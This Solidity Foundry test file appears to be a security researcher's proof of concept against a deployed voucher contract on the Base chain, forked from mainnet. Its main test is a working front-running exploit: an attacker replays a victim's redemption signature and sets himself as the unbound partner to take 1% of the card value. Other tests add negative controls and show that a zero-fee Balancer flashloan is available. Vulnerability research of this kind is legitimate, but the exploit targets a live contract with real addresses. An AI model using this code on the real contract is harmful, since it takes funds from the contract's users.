// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";

interface IUniVoucher {
    function depositETH(address slotId, uint256 amount, string calldata message, string calldata encryptedPrivateKey) external payable;
    function redeemCard(string calldata cardId, address payable to, bytes calldata signature, address payable partner) external;
    function getCardId(address slotId) external view returns (string memory);
    function getCardData(string calldata cardId) external view returns (
        bool active, address tokenAddress, uint256 tokenAmount, uint256 feePaid,
        address creator, string memory message, string memory encryptedPrivateKey,
        address slotId, uint256 timestamp, address redeemedBy, address cancelledBy,
        address partnerAddress, uint256 finalizedTimestamp
    );
    function feePercentage() external view returns (uint256);
    function nextCardNumber() external view returns (uint256);
    function owner() external view returns (address);
    function withdrawFees(address tokenAddress) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IFlashLoanRecipient {
    function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory userData
    ) external;
}

interface IBalancerVault {
    function flashLoan(
        IFlashLoanRecipient recipient,
        IERC20[] memory tokens,
        uint256[] memory amounts,
        bytes memory userData
    ) external;
    function getProtocolFeesCollector() external view returns (address);
}

contract UniVoucherLiveForkTest is Test, IFlashLoanRecipient {
    address constant UNI = 0x51553818203e38ce0E78e4dA05C07ac779ec5b58;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    uint256 constant PINNED_BLOCK = 74767949;

    IUniVoucher uni;
    uint256 public balancerReceived;
    uint256 public balancerFee;

    function setUp() public {
        vm.createSelectFork("https://base-rpc.publicnode.com", PINNED_BLOCK);
        uni = IUniVoucher(UNI);
    }

    function test_liveState() public view {
        (bool active, address token, uint256 amount,,,,,,, address redeemedBy,, address partner, uint256 finalized) =
            uni.getCardData("1022827");
        console.log("card_1022827_active", active);
        console.log("card_1022827_token", token);
        console.log("card_1022827_amount", amount);
        console.log("card_1022827_redeemedBy", redeemedBy);
        console.log("card_1022827_partner", partner);
        console.log("card_1022827_finalized", finalized);
        console.log("nextCardNumber", uni.nextCardNumber());
        console.log("owner", uni.owner());
    }

    // Positive PoC against deployed bytecode at fresh pin: victim 10 ETH card, attacker copies
    // signature and sets unbound partner=attacker. Synthetic deposit makes victim whole in test.
    function test_partnerFrontrunStealsOnePercent_liveCode() public {
        uint256 victimKey = uint256(keccak256("univoucher-victim-key-live"));
        address victim = vm.addr(victimKey);
        address attacker = address(0xA11CE);
        address victimTo = address(0xBEEF);
        uint256 amount = 10 ether;
        uint256 fee = (amount * uni.feePercentage()) / 10_000;
        vm.deal(address(this), 20 ether);
        vm.deal(victim, 20 ether);
        uni.depositETH{value: amount + fee}(victim, amount, "gift", "enc");
        string memory cardId = uni.getCardId(victim);
        bytes32 msgHash = keccak256(abi.encodePacked("Redeem card:", cardId, "to:", victimTo));
        bytes32 ethSigned = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", msgHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimKey, ethSigned);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 attBefore = attacker.balance;
        uint256 toBefore = victimTo.balance;
        vm.prank(attacker);
        uint256 g0 = gasleft();
        uni.redeemCard(cardId, payable(victimTo), sig, payable(attacker));
        uint256 redeemGas = g0 - gasleft();
        uint256 attackerGain = attacker.balance - attBefore;
        uint256 victimGain = victimTo.balance - toBefore;
        console.log("cardId", cardId);
        console.log("attackerPartnerGainWei", attackerGain);
        console.log("victimToGainWei", victimGain);
        console.log("redeemCardGas", redeemGas);
        require(attackerGain == amount / 100, "1% partner skim not received");
        require(victimGain == amount - amount / 100, "recipient shortfall mismatch");
    }

    // Negative control: without a valid leaked signature an attacker cannot redeem any live card.
    function test_attackerCannotRedeemActiveCardWithoutSignature() public {
        (bool active,, uint256 amount,,,,,,, address redeemedBy,, address partner,) = uni.getCardData("1022827");
        require(active && redeemedBy == address(0) && partner == address(0), "card not active");
        require(amount == 1, "expected dust card");
        bytes memory badSig = abi.encodePacked(bytes32(uint256(1)), bytes32(uint256(2)), uint8(27));
        vm.prank(address(0xA11CE));
        vm.expectRevert("Invalid signature");
        uni.redeemCard("1022827", payable(address(0xA11CE)), badSig, payable(address(0xA11CE)));
    }

    // Negative control: attacker cannot call owner-only withdrawFees.
    function test_attackerCannotWithdrawFees() public {
        vm.prank(address(0xA11CE));
        vm.expectRevert();
        uni.withdrawFees(address(0));
    }

    // Flashloanability proof: Balancer V2 Vault on Base has live WETH liquidity and 0 fee;
    // flashLoan callback repays in full within one transaction.
    function test_balancerFlashloanFeasible() public {
        address vault = BALANCER_VAULT;
        uint256 vaultWeth = IERC20(WETH).balanceOf(vault);
        address feeCollector = IBalancerVault(vault).getProtocolFeesCollector();
        console.log("vaultWethBalance", vaultWeth);
        console.log("feeCollector", feeCollector);
        IERC20[] memory tokens = new IERC20[](1);
        tokens[0] = IERC20(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 0.01 ether;
        vm.prank(address(this));
        IBalancerVault(vault).flashLoan(this, tokens, amounts, "");
        console.log("received", balancerReceived);
        console.log("fee", balancerFee);
        require(balancerReceived == 0.01 ether, "flashloan not received");
        require(balancerFee == 0, "expected zero fee");
    }

    function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory
    ) external override {
        balancerReceived = tokens[0].balanceOf(address(this));
        balancerFee = feeAmounts[0];
        // Balancer V2 requires recipient to transfer principal+fee back to Vault inside callback
        require(tokens[0].transfer(msg.sender, amounts[0] + feeAmounts[0]), "repay failed");
    }
}
